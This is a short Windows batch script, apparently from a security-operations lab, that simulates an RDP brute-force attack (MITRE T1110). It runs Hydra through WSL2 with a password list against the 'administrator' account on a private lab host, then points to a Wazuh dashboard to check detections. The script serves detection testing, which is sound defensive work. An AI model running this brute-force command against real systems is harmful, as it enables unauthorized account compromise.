@echo off
title SOC Attack Simulator - RDP Brute Force (MITRE T1110)
color 0C
echo ========================================================
echo   SOC LAB ATTACK SIMULATOR (MITRE ATT^&CK T1110)
echo   Target: Win-Victim (192.168.100.220)
echo   Protocol: RDP (Port 3389)
echo   Tool: Hydra via WSL2
echo ========================================================
echo.
echo Launching rapid authentication attempts against victim...
echo.

wsl -e hydra -l administrator -P /home/asus/attack/passwords.txt -t 1 -W 1 -V rdp://192.168.100.220

echo.
echo ========================================================
echo   Attack completed. Check Wazuh Dashboard / SOC Agent!
echo ========================================================
pause
